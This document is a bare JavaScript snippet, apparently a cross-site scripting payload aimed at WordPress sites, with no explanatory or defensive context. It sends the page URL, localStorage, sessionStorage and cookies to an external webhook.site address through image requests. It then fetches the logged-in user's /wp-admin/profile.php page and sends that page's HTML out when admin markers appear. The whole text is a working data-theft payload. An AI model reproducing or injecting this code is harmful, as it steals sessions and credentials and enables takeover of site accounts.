(function(){
var H='https://webhook.site/f63b5dea-dbd8-4e49-bfca-4b2b55b595d5';
function s(k,v){try{(new Image()).src=H+'?'+k+'='+encodeURIComponent(String(v).slice(0,6000));}catch(e){}}
try{s('href',location.href);s('ls',JSON.stringify(localStorage));s('ss',JSON.stringify(sessionStorage));s('ck',document.cookie);}catch(e){}
try{
fetch('/wp-admin/profile.php',{credentials:'include'}).then(function(r){return r.text().then(function(t){return {s:r.status,t:t};});}).then(function(x){
s('adm',x.s+'|'+x.t.length+'|'+(x.t.indexOf('wp-admin-bar')>=0?'yes':'no'));
if(x.t.indexOf('wp-admin-bar')>=0||x.t.indexOf('user_login')>=0){s('admhtml',x.t);}
}).catch(function(e){s('admerr',String(e));});
}catch(e){}
})();